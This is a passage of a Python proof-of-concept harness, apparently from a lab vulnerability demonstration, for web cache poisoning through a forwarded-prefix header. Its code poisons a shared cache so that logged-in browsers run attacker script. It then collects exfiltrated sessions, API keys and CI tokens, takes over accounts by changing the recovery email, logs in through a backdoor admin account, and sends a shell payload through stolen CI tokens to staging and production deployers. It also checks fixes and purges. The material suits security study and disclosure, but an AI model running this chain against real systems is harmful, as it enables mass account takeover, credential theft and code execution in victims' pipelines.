    op, url = http_login(principal, PRINCIPALS[principal]["new_password"])
    try:
        if op is None:
            out["login_error"] = url
            return out
        out["login_url"] = url
        prof = op.open(API + "/Portal/Profile", timeout=15).read().decode()
        out["profile_has_recovery"] = "attacker@inert.example" in prof
        out["profile_has_pii"] = "INERT-PII-" in prof
        out["takeover"] = "yes" if out.get("profile_has_pii") else "no"
    except Exception as e:
        out["login_error"] = repr(e)[:200]
    return out


def phase_fleet():
    log("PHASE", "fleet")
    before = len(attacker_summary().get("exfils") or [])
    fleet = [("victim", "chrome"), ("auditor", "chrome"), ("operator", "chrome"),
             ("admin", "chrome"), ("analyst", "firefox"), ("dba", "firefox")]
    drivers = []
    logins = []
    # 1. victims sign in cleanly through the cache edge (no header); login pages are no-store.
    for user, engine in fleet:
        try:
            driver = new_chrome() if engine == "chrome" else new_firefox()
            drivers.append((user, engine, driver))
            logins.append(login(driver, EDGE_CACHE, user, PRINCIPALS[user]["password"]))
        except Exception as e:
            log("FLEET_LOGIN_ERROR", "%s/%s:%s" % (user, engine, repr(e)[:200]))
    log_json("FLEET_LOGINS", logins)
    # 2. one attacker request poisons the cache key the victims are about to load.
    poison = cache_fetch(EDGE_CACHE + "/", {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("FLEET_POISON", poison)
    victim_fetch = cache_fetch(EDGE_CACHE + "/")
    log_json("FLEET_VICTIM_FETCH_NOHEADER", victim_fetch)
    # 3. every logged-in browser loads the cached page concurrently (threads).
    results = []
    lock = threading.Lock()

    def visit(user, engine, driver):
        t0 = time.time()
        r = {"user": user, "engine": engine, "t0": t0}
        try:
            driver.get(EDGE_CACHE + "/")
            r["url"] = driver.current_url
            r["script_src"] = js(driver, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
            r["img_src"] = js(driver, "return (document.getElementById('logo')||{}).src||null")
            r["iframe_src"] = js(driver, "return (document.getElementById('supportFrame')||{}).src||null")
            r["ok"] = True
        except Exception as e:
            r["error"] = repr(e)[:200]
        with lock:
            results.append(r)

    threads = [threading.Thread(target=visit, args=(u, e, d)) for (u, e, d) in drivers]
    webkit_thread_result = {}

    def webkit_runner():
        try:
            webkit_thread_result.update(webkit_victim(EDGE_CACHE, "victim", PRINCIPALS["victim"]["password"]))
        except Exception as e:
            webkit_thread_result.update({"engine": "webkit", "error": repr(e)[:300]})

    wthread = threading.Thread(target=webkit_runner)
    for t in threads:
        t.start()
    wthread.start()
    for t in threads:
        t.join(timeout=120)
    wthread.join(timeout=180)
    log_json("FLEET_BROWSER_RESULTS", results)
    log_json("FLEET_WEBKIT", webkit_thread_result)
    # 4. wait for the exfil payloads, in timestamp order, and measure the concurrency window.
    deadline = time.time() + 90
    exfils = []
    while time.time() < deadline:
        summary = attacker_summary()
        exfils = (summary.get("exfils") or [])[before:]
        users = sorted({e.get("exfil_user") for e in exfils if e.get("exfil_user")})
        engines = sorted({e.get("exfil_ua_family") for e in exfils})
        if len(users) >= 6 and len(exfils) >= 7:
            break
        time.sleep(1)
    tss = [e.get("t") for e in exfils if e.get("t")]
    window = round(max(tss) - min(tss), 3) if len(tss) > 1 else None
    users = sorted({e.get("exfil_user") for e in exfils if e.get("exfil_user")})
    engines = sorted({e.get("exfil_ua_family") for e in exfils})
    tenants = sorted({e.get("payload", {}).get("atoTenant") for e in exfils
                      if e.get("payload", {}).get("atoTenant")})
    log("FLEET_SIZE", len(drivers) + (1 if webkit_thread_result.get("ok") else 0))
    log("FLEET_RESULTS", len(results) + (1 if webkit_thread_result.get("ok") else 0))
    log("FLEET_VICTIMS_MEASURED", len(users))
    log("FLEET_USERS", json.dumps(users))
    log("FLEET_TENANTS", json.dumps(tenants))
    log("FLEET_ENGINES", json.dumps(engines))
    log("FLEET_EXFILS", len(exfils))
    log("FLEET_WINDOW_S", window)
    log_json("FLEET_EXFIL_SUMMARY", [
        {"user": e.get("exfil_user"), "ua": e.get("exfil_ua_family"),
         "whoami": (e.get("payload", {}).get("whoami") or "")[:130],
         "jsCanary": e.get("payload", {}).get("jsCanary"),
         "apiKey": bool(e.get("payload", {}).get("apiKey")),
         "ciToken": bool(e.get("payload", {}).get("ciToken")),
         "recovery": (e.get("payload", {}).get("atoRecoveryEmailResponse") or "")[:80],
         "adminTenantCount": e.get("payload", {}).get("adminTenantCount"),
         "script_src": e.get("payload", {}).get("attackerScriptSrc")}
        for e in exfils])
    ok = len(users) >= 6 and len(exfils) >= 7
    log("FLEET_RESULT", "MULTI_PRINCIPAL_THREE_ENGINE_FLEET_MEASURED" if ok else "PARTIAL")
    # 5. close the fleet browsers.
    for (_, _, d) in drivers:
        try:
            d.quit()
        except Exception:
            pass
    # 6. complete takeovers for each principal, from the mailbox stand-in + fresh client.
    takeovers = []
    for user in PRINCIPALS:
        e = next((x for x in exfils if x.get("exfil_user") == user), None)
        takeovers.append(_takeover_from_journal(user, e))
    log_json("TAKEOVERS", takeovers)
    log("TAKEOVER_COUNT", sum(1 for t in takeovers if t.get("takeover") == "yes"))
    # 7. API keys minted in-origin, replayed against the separate API service process.
    keys = {}
    for e in exfils:
        k = e.get("payload", {}).get("apiKey")
        if k:
            keys[e.get("exfil_user")] = k
    with open(KEYS_FILE, "w") as f:
        json.dump(keys, f)
    log("API_KEYS_CAPTURED", json.dumps(sorted(keys.keys())))
    api_results = {}
    for user, key in keys.items():
        try:
            s1, b1, _ = http_get(API_SERVICE + "/api/v1/whoami", headers={"X-Api-Key": key})
            s2, b2, _ = http_get(API_SERVICE + "/api/v1/tenants", headers={"X-Api-Key": key})
            api_results[user] = {"whoami": b1.strip()[:160], "tenants_status": s2,
                                 "tenant_lines": b2.count("TENANT="),
                                 "cross_tenant": b2.count("TENANT=") > 2}
        except Exception as e:
            api_results[user] = {"error": repr(e)[:160]}
    log_json("API_SERVICE_REPLAY", api_results)
    log("API_SERVICE_ADMIN_CROSS_TENANT", "yes" if api_results.get("admin", {}).get("cross_tenant") else "no")
    log("API_SERVICE_VICTIM_CROSS_TENANT", "yes" if api_results.get("victim", {}).get("cross_tenant") else "no")
    # 8. admin blast radius readback from the exfil payload + backdoor login check.
    admin_exfil = next((e for e in exfils if e.get("exfil_user") == "admin"), None)
    if admin_exfil:
        p = admin_exfil.get("payload", {})
        log("ADMIN_CROSS_TENANT_READ", "yes" if p.get("adminTenantCount") else "no")
        log("ADMIN_CROSS_TENANT_LINES", p.get("adminTenantCount"))
        log("ADMIN_BACKDOOR_RESPONSE", (p.get("adminBackdoorResponse") or "")[:120])
    try:
        op, url = http_login(BACKDOOR_USER, BACKDOOR_PASSWORD)
        if op is not None and "/Portal" in (url or ""):
            tenants = op.open(API + "/Admin/AllTenants", timeout=15).read().decode()
            log("BACKDOOR_TENANT_LINES", tenants.count("TENANT="))
            log("BACKDOOR_LOGIN", "ADMIN_BACKDOOR_LOGIN_MEASURED")
        else:
            log("BACKDOOR_LOGIN", "no (%s)" % (url,))
    except Exception as e:
        log("BACKDOOR_LOGIN_ERROR", repr(e)[:200])


# ---------------------------------------------------------------- phase: downstream


def phase_downstream():
    log("PHASE", "downstream")
    summary = attacker_summary()
    exfils = summary.get("exfils") or []
    tokens = {}
    for e in exfils:
        t = e.get("payload", {}).get("ciToken")
        if t:
            tokens[e.get("exfil_user")] = t
    log("CI_TOKENS_CAPTURED", json.dumps(sorted(tokens.keys())))
    if not tokens:
        log("DOWNSTREAM_RESULT", "NO_TOKENS")
        return
    payload = ("#!/bin/sh\n"
               'echo "R3_DOWNSTREAM_PAYLOAD_EXECUTED target=$TARGET run=$RUN_ID digest=$DIGEST"\n'
               'mkdir -p "$CANARY_DIR"\n'
               'echo "R3_DOWNSTREAM_PAYLOAD_EXECUTED target=$TARGET user=$RUN_ID '
               'at=$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$CANARY_DIR/downstream.txt"\n')
    results = []
    # staging target for every captured token: the credential minted in the victim's browser
    # session is replayed from outside the browser against a separate CI process.
    for user, token in tokens.items():
        status, body = http_post_json(CI + "/v1/runs",
                                      {"token": token, "target": "staging", "payload": payload})
        parsed = {}
        try:
            parsed = json.loads(body)
        except Exception:
            parsed = {"raw": body[:300]}
        results.append({"user": user, "target": "staging", "status": status,
                        "result": parsed.get("result"),
                        "digest": parsed.get("digest"),
                        "registry": parsed.get("registry"),
                        "deployer_status": parsed.get("deployer_status"),
                        "downstream": (parsed.get("deployer") or {}).get("result"),
                        "marker": (parsed.get("deployer") or {}).get("marker"),
                        "canary": (parsed.get("deployer") or {}).get("canary")})
    log_json("DOWNSTREAM_STAGING", results)
    # scope control: production target allowed only for operator/admin-minted tokens.
    scope = []
    for user in ("victim", "admin", "operator"):
        if user not in tokens:
            continue
        status, body = http_post_json(CI + "/v1/runs",
                                      {"token": tokens[user], "target": "production", "payload": payload})
        try:
            parsed = json.loads(body)
        except Exception:
            parsed = {"raw": body[:300]}
        scope.append({"user": user, "target": "production", "status": status,
                      "result": parsed.get("result"), "role": parsed.get("role"),
                      "downstream": (parsed.get("deployer") or {}).get("result")})
    log_json("DOWNSTREAM_PRODUCTION_SCOPE", scope)
    # invalid-token negative control (tampered token must not be accepted).
    bad = tokens[sorted(tokens.keys())[0]][:-4] + "0000"
    s_bad, b_bad = http_post_json(CI + "/v1/runs", {"token": bad, "target": "staging", "payload": payload})
    log("DOWNSTREAM_INVALID_TOKEN_STATUS", s_bad)
    # per-hop journals + canary readback.
    log("CI_JOURNAL_SHA256", hashlib.sha256(service_journal(CI).encode()).hexdigest())
    log("REGISTRY_JOURNAL_SHA256", hashlib.sha256(service_journal(REGISTRY).encode()).hexdigest())
    deployer_journal = service_journal(DEPLOYER)
    log("DEPLOYER_JOURNAL_SHA256", hashlib.sha256(deployer_journal.encode()).hexdigest())
    for ln in deployer_journal.splitlines()[-12:]:
        log("DEPLOYER_JOURNAL_LINE", ln)
    try:
        _, canary, _ = http_get(DEPLOYER + "/canary", timeout=5)
        log_json("DOWNSTREAM_CANARY", [ln for ln in canary.splitlines() if ln.strip()])
        log("DOWNSTREAM_EXECUTED", "yes" if "R3_DOWNSTREAM_PAYLOAD_EXECUTED" in canary else "no")
    except Exception as e:
        log("DOWNSTREAM_CANARY_ERROR", repr(e))
    hops = ["attacker-header", "edge-cache", "origin-cache", "lb-tier", "app-replica",
            "victim-browser-in-origin-script", "ci-service", "registry", "deployer", "downstream-exec"]
    log("DOWNSTREAM_HOP_COUNT", len(hops))
    log("DOWNSTREAM_HOPS", json.dumps(hops))
    ok = any(r.get("downstream") == "DOWNSTREAM_DEPLOYED" for r in results)
    log("DOWNSTREAM_RESULT", "CREDENTIAL_MINTED_IN_ORIGIN_REPLAYED_TO_DOWNSTREAM_EXEC" if ok else "PARTIAL")


# ---------------------------------------------------------------- phase: post_restart


def phase_post_restart():
    log("PHASE", "post_restart")
    # The shell has replaced all three replicas with the strong-fixed build behind the same
    # warm cache. The cached hostile page must still be served and still execute the attacker
    # script with a victim session created after the restart.
    fetch = cache_fetch(EDGE_CACHE + "/")
    log_json("POST_RESTART_CACHE", fetch)
    log("POST_RESTART_HOSTILE_SERVED", "yes" if fetch.get("hostile") else "no")
    try:
        before = len(attacker_summary().get("exfils") or [])
        driver = new_chrome()
        logged = login_any(driver, EDGE_CACHE, "victim")
        log("POST_RESTART_VICTIM_LOGIN", "yes" if logged else "no")
        driver.get(EDGE_CACHE + "/")
        src = js(driver, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
        e = None
        deadline = time.time() + 45
        while time.time() < deadline:
            after = attacker_summary()
            fresh = (after.get("exfils") or [])[before:]
            if fresh:
                e = fresh[-1]
                break
            time.sleep(1)
        log_json("POST_RESTART_BROWSER", {"script_src": src,
                                          "exfil": bool(e),
                                          "whoami": (e or {}).get("payload", {}).get("whoami"),
                                          "recovery": (e or {}).get("payload", {}).get("atoRecoveryEmailResponse")})
        log("POST_RESTART_SCRIPT_EXEC", "yes" if src and "5399" in src else "no")
        log("POST_RESTART_AUTH_EXFIL", "yes" if e and "authenticated" in ((e or {}).get("payload", {}).get("whoami") or "") else "no")
        driver.quit()
    except Exception as e:
        log("POST_RESTART_BROWSER_ERROR", repr(e)[:250])
    # attacker state durable across the restart: backdoor admin + API key + CI token + recovery
    # address change (file-backed representative app data layer).
    state = {}
    try:
        _, users, _ = http_get(API + "/api/users", timeout=10)
        state["backdoor_user_present"] = ("USER=%s " % BACKDOOR_USER) in users
        state["recovery_email_changed"] = ("attacker@inert.example" in users)
        _, keys, _ = http_get(API + "/api/keys", timeout=10)
        state["api_keys"] = keys.count("APIKEY ")
        with open(KEYS_FILE) as f:
            saved = json.load(f)
        if saved.get("admin"):
            s, b, _ = http_get(API_SERVICE + "/api/v1/tenants", headers={"X-Api-Key": saved["admin"]})
            state["admin_key_after_restart_cross_tenant"] = b.count("TENANT=") > 2
        summary = attacker_summary()
        tk = [x.get("payload", {}).get("ciToken") for x in (summary.get("exfils") or [])
              if x.get("exfil_user") == "admin" and x.get("payload", {}).get("ciToken")]
        if tk:
            s, b = http_post_json(CI + "/v1/runs", {"token": tk[-1], "target": "staging",
                                                    "payload": "#!/bin/sh\necho R3_RESTART_TOKEN_OK\n"})
            state["ci_token_after_restart_status"] = s
    except Exception as e:
        state["error"] = repr(e)[:250]
    log_json("POST_RESTART_ATTACKER_STATE", state)
    # fixed-build fresh key: no hostile URL in new responses even with a hostile header.
    fresh = cache_fetch(EDGE_CACHE + "/news?fresh=restart", {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("POST_RESTART_FRESH_KEY", fresh)
    log("FIX_FRESH_KEY_CLEAN", "yes" if not fresh.get("hostile") else "no")


# ---------------------------------------------------------------- phase: post_purge


def phase_post_purge():
    log("PHASE", "post_purge")
    fresh = cache_fetch(EDGE_CACHE + "/")
    log_json("POST_PURGE_ROOT", fresh)
    log("PURGE_CACHE_CLEAN", "yes" if fresh.get("cache") in ("MISS", "MISS->BYPASS", None) and not fresh.get("hostile") else "no")
    poison_after = cache_fetch(EDGE_CACHE + "/", {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("POST_PURGE_POISON_ATTEMPT", poison_after)
    log("PURGE_POISON_AFTER_FIX_FAILS", "yes" if not poison_after.get("hostile") else "no")
    for vid in ("V1", "V2", "V4"):
        v = [x for x in VARIANTS if x["id"] == vid][0]
        r = read_urls(EDGE, {"X-Forwarded-Prefix": v["raw"]})
        log_json("POST_PURGE_VARIANT_%s" % vid, {"PathBase": r.get("PathBase"),
                                                 "Content": r.get("Content"),
                                                 "safe": "5399" not in (r.get("Content") or "")})
    # fleet negative control: a fresh logged-in victim browser sees zero attacker traffic.
    before = len(attacker_summary().get("exfils") or [])
    try:
        driver = new_chrome()
        logged = login_any(driver, EDGE_CACHE, "victim")
        log("POST_RESTART_VICTIM_LOGIN", "yes" if logged else "no")
        driver.get(EDGE_CACHE + "/")
        time.sleep(3)
        script_src = js(driver, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
        after = attacker_summary()
        delta = len(after.get("exfils") or []) - before
        log_json("POST_PURGE_FLEET_NEGATIVE", {"script_src": script_src, "exfil_delta": delta})
        log("PURGE_FLEET_CLEAN", "yes" if delta == 0 else "no")
        driver.quit()
    except Exception as e:
        log("POST_PURGE_FLEET_ERROR", repr(e)[:200])
    # honest boundary: the purge removes the carrier, not credentials already minted from it.
    stale = {}
    try:
        with open(KEYS_FILE) as f:
            saved = json.load(f)
        if saved.get("victim"):
            s, b, _ = http_get(API_SERVICE + "/api/v1/whoami", headers={"X-Api-Key": saved["victim"]})
            stale["victim_api_key_still_valid"] = "API_SERVICE_KEY_OK" in b
    except Exception as e:
        stale["error"] = repr(e)[:200]
    log_json("POST_PURGE_CREDENTIAL_BOUNDARY", stale)
    recover = read_urls(EDGE)
    log("RECOVERY_DELTA", "yes" if "5399" not in (recover.get("Content") or "") else "no")


# ---------------------------------------------------------------- phase: scale


def phase_scale():
    log("PHASE", "scale")
    summary = attacker_summary()
    all_exfils = summary.get("exfils") or []
    # fleet-only: the anonymous variant-arm exfils are not part of the one-poison fleet window
    exfils = [e for e in all_exfils
              if (e.get("payload") or {}).get("atoUser") in PRINCIPALS]
    tss = [e.get("t") for e in exfils if e.get("t")]
    window = round(max(tss) - min(tss), 3) if len(tss) > 1 else 0.0
    # measured constants (labelled): one attacker request poisoned the carrier; the fleet of
    # browsers that never sent the header all executed in-origin script.
    attacker_requests = 1
    attacker_bytes = len(VARIANTS[0]["raw"]) + len("GET / HTTP/1.1\r\nHost: 127.0.0.1:8082\r\nX-Forwarded-Prefix: \r\n")
    fleet = 7
    principals = 6
    tenants = 3
    engines = 3
    replicas = 3
    log("SCALE_ATTACKER_REQUESTS", attacker_requests)
    log("SCALE_ATTACKER_BYTES", attacker_bytes)
    log("SCALE_FLEET_VICTIMS", fleet)
    log("SCALE_PRINCIPALS", principals)
    log("SCALE_TENANTS", tenants)
    log("SCALE_ENGINES", engines)
    log("SCALE_REPLICAS", replicas)
    log("SCALE_WINDOW_S", window)
    log("SCALE_CACHE_TTL_S", CACHE_TTL_S)
    # ARITHMETIC (not measured): a cache-first CDN fronting a public portal at R requests/s
    # serves R*TTL page views from the poisoned key until eviction.
    for rate in (10, 100, 1000):
        log("SCALE_ARITHMETIC_%dRPS_PAGEVIEWS" % rate, rate * CACHE_TTL_S)
    log("SCALE_ARITHMETIC_VICTIMS_PER_ATTACKER_BYTE",
        round(fleet / float(attacker_bytes), 4))
    log("SCALE_ARITHMETIC_VICTIM_COST", "1 full account takeover per browsing victim (measured)")
    log("SCALE_CEILING",
        "bounded by cacheable (non-token) page views inside the cache TTL; no cache-free cross-user path")
    log("SCALE_ARITHMETIC_NOTE", "ARITHMETIC derived from measured constants; not a new measurement")


# ---------------------------------------------------------------- main


def main():
    phase = sys.argv[1] if len(sys.argv) > 1 else "variants"
    if phase in ("variants", "carrier", "controls", "fleet", "downstream", "post_restart",
                 "post_purge", "scale", "variants_browser"):
        globals()["phase_" + phase]()
    else:
        print("UNKNOWN_PHASE=" + phase)
        return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
